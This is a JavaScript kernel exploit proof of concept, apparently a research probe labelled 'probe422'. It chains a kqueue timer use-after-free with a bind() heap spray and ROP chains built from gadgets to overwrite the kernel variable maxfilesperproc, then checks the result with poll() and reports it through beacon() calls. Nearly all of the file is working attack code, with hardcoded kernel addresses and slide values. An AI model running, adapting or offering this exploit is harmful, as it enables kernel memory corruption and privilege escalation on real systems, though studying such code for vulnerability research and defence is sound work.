// probe422 — close-burst + self-draining bind spray. No single victim.
//
// Arm K spread -15 timers, close(kq) (frees all hooks; fired tasks stay
// queued), then immediately release a helper that does N x bind(120) with the
// fake task bytes. The 125-deep quarantine fills/dumps and the spray allocates
// from it, overwriting freed hooks. Any queued expiry task that reads a sprayed
// hook executes write32(maxfilesperproc,128).
const SYS = { kqueue: 362, kevent: 363, close: 6, socket: 97, socketpair: 135, bind: 104, recvfrom: 29, sendto: 133, nanosleep: 240, poll: 209 };
const K = 700, BASE_NS = 100000, A_FIXED = 1897, NB = 280, SA_LEN = 120;
const P422_THUNK0 = 0xffffffff80472868n, P422_MAXF0 = 0xffffffff83b60428n;
const P422_SLIDE = 0x5e220000n;
const P422_BIG = 129;
let ch = 0, tsArr = 0, sa = 0, pbig = 0, gatefds = 0, wakebuf = 0, buf8 = 0, parkTs = 0;
let kqC = -1, bsock = -1, gateRd = -1, gateWr = -1;
let armC = -2, closeC = -2, wake = -2, post129 = -2, post129e = -1, late129 = -2;
const sprayParam = { p: 0 };
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillBurst() {
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * A_FIXED;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function buildSa() {
  const thunk = P422_THUNK0 + P422_SLIDE;
  const target = P422_MAXF0 + P422_SLIDE;
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write32(sa + 0x48, 0);
  write32(sa + 0x50, 128);
  write64(sa + 0x58, thunk);
  write64(sa + 0x60, target);
}
function buildBig() {
  for (let i = 0; i < P422_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function makeThread(t, stSize, body) {
  const st = malloc(stSize);
  const param = malloc(0x68);
  const tl = malloc(0x40); const ct = malloc(8); const pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x10, st);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tl);
  write64(param + 0x30, ct);
  write64(param + 0x38, pt);
  return param;
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  sa = malloc(SA_LEN);
  pbig = malloc(P422_BIG * 8);
  gatefds = malloc(8); wakebuf = malloc(16); buf8 = malloc(8); parkTs = malloc(16);
  for (let i = 0; i < 16; i++) write8(wakebuf + i, 0x41);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  buildSa();
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, gatefds], tag: 'gate' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    fillBurst(); buildSa();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (!sprayParam.p) {
      sprayParam.p = makeThread(t, 0x5800, (hb, hH) => {
        // gate: recvfrom(gateRd, buf8, 1, 0,0,0)
        hb.push(t.pop_rax); hb.push(SYS.recvfrom);
        hb.push(t.pop_rdi); hb.push(gateRd);
        hb.push(t.pop_rsi); hb.push(buf8);
        hb.push(t.pop_rdx); hb.push(1);
        hb.push(t.pop_rcx); hb.push(0);
        hb.push(t.pop_r8); hb.push(0);
        hb.push(t.pop_r9); hb.push(0);
        hb.push(t.syscall_wrapper);
        for (let k = 0; k < NB; k++) {
          hb.push(t.pop_rax); hb.push(SYS.bind);
          hb.push(t.pop_rdi); hb.push(bsock);
          hb.push(t.pop_rsi); hb.push(sa);
          hb.push(t.pop_rdx); hb.push(SA_LEN);
          hb.push(t.syscall_wrapper);
        }
        const park = hb.length;
        hb.push(t.pop_rax); hb.push(SYS.nanosleep);
        hb.push(t.pop_rdi); hb.push(parkTs);
        hb.push(t.pop_rsi); hb.push(0);
        hb.push(t.syscall_wrapper);
        hb.push(t.pop_rsp); hb.push(hH + park * 8);
      });
    }
    return [
      { address: thrNew, args: [sprayParam.p, 0x68], tag: 'spray' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armC' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeC' },
      { rax: SYS.sendto, address: t.syscall_wrapper, args: [gateWr, wakebuf, 1, 0, 0, 0], tag: 'wake' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    buildBig();
    return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P422_BIG, 0], tag: 'post129' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  buildBig();
  return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P422_BIG, 0], tag: 'late129' },
          { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqC = num(v[1]); bsock = num(v[2]);
    try { gateRd = read_uint32(read_memory(gatefds, 4, 's'), 0); gateWr = read_uint32(read_memory(gatefds + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    armC = num(v[2]); closeC = num(v[3]); wake = num(v[4]);
    beacon('P422B', `armC=${armC}|closeC=${closeC}|wake=${wake}|bsock=${bsock}|gate=${gateRd},${gateWr}|K=${K}|a=${A_FIXED}`);
    return false;
  }
  if (R === 2) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P422P', `post129=${post129}/${post129e}`);
    return false;
  }
  late129 = num(v[1]);
  beacon('P422LATE', `late129=${late129}`);
  return false;
}
function poc_finish() {
  beacon('P422', `armC=${armC}|close=${closeC}|wake=${wake}|post129=${post129}/${post129e}|late=${late129}`);
}
